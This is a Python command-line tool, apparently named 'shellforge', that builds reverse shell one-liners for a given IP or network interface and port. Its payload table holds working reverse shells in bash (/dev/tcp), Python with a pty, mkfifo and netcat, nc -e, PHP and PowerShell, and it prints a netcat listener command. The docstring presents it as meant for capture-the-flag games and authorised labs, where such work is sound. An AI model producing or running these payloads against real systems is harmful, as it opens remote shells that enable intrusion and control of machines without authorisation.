#!/usr/bin/env python3
"""Fill in a standard reverse shell one-liner with your IP and port. For CTFs and authorised labs."""

import argparse
import ipaddress
import re
import socket
import struct
import sys

# %(host)s and %(port)s are filled in after both are validated, so quotes can't break out.
PAYLOADS = {
    "bash": ("Bash, /dev/tcp", "bash -c 'bash -i >& /dev/tcp/%(host)s/%(port)s 0>&1'"),
    "python": (
        "Python 3, with a pty",
        "python3 -c 'import os,pty,socket;s=socket.socket();s.connect((\"%(host)s\",%(port)s));"
        "[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"/bin/sh\")'",
    ),
    "mkfifo": (
        "Netcat, any version",
        "rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc %(host)s %(port)s >/tmp/f",
    ),
    "nc": ("Netcat with -e (traditional, ncat)", "nc %(host)s %(port)s -e /bin/sh"),
    "php": (
        "PHP command line",
        "php -r '$sock=fsockopen(\"%(host)s\",%(port)s);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    ),
    "powershell": (
        "Windows PowerShell",
        "powershell -NoProfile -Command \"$c=New-Object Net.Sockets.TCPClient('%(host)s',%(port)s);"
        "$s=$c.GetStream();$r=New-Object IO.StreamReader($s);$w=New-Object IO.StreamWriter($s);"
        "$w.AutoFlush=$true;while($c.Connected){$w.Write('PS '+(Get-Location).Path+'> ');"
        "$l=$r.ReadLine();if($l -eq $null){break};"
        "$w.Write((Invoke-Expression $l 2>&1|Out-String))};$c.Close()\"",
    ),
}


def interface_ip(name):
    """Return the IPv4 address of a network interface, or None. Linux only."""
    import fcntl

    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        try:
            reply = fcntl.ioctl(s, 0x8915, struct.pack("256s", name.encode()[:15]))  # SIOCGIFADDR
        except OSError:
            return None
    return socket.inet_ntoa(reply[20:24])


def host_arg(value):
    try:
        return str(ipaddress.IPv4Address(value))
    except ValueError:
        pass
    if re.fullmatch(r"[\d.]+", value):
        raise argparse.ArgumentTypeError(f"{value} is not a valid IPv4 address")
    if value in (name for _, name in socket.if_nameindex()):
        ip = interface_ip(value)
        if ip:
            return ip
        raise argparse.ArgumentTypeError(f"{value} has no IPv4 address")
    if re.fullmatch(r"tun\d+", value):
        raise argparse.ArgumentTypeError(f"{value} not found, is your VPN connected?")
    if re.fullmatch(r"[A-Za-z0-9-]+(\.[A-Za-z0-9-]+)+", value):
        return value
    raise argparse.ArgumentTypeError(f"{value} is not an IP, interface or hostname")


def port_arg(value):
    if value.isascii() and value.isdigit() and 1 <= int(value) <= 65535:
        return int(value)
    raise argparse.ArgumentTypeError(f"{value} is not a port between 1 and 65535")


def build(name, host, port):
    return PAYLOADS[name][1] % {"host": host, "port": port}


def ask():
    names = list(PAYLOADS)
    for number, name in enumerate(names, 1):
        print(f"  {number}  {name:<11} {PAYLOADS[name][0]}", file=sys.stderr)
    print("\nPayload: ", end="", file=sys.stderr, flush=True)
    choice = sys.stdin.readline().strip().lower()
    if choice in names:
        return choice
    if choice.isdigit() and 1 <= int(choice) <= len(names):
        return names[int(choice) - 1]
    sys.exit("Choose a number or a name from the list." if choice else "Nothing chosen.")


def main(argv=None):
    parser = argparse.ArgumentParser(prog="shellforge", description=__doc__)
    parser.add_argument("host", type=host_arg, help="your IP, or an interface such as tun0")
    parser.add_argument("port", type=port_arg, help="the port you listen on")
    parser.add_argument(
        "payload", nargs="?", choices=PAYLOADS, help="skips the menu and prints only this payload"
    )
    argv = sys.argv[1:] if argv is None else argv
    args = parser.parse_args(["tun0" if a == "--tun0" else a for a in argv])

    # Only the payload goes to stdout, so it can be piped or redirected.
    name = args.payload or ask()
    print(f"Listen first: nc -lvnp {args.port}\n", file=sys.stderr)
    print(build(name, args.host, args.port))


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit("\nStopped.")
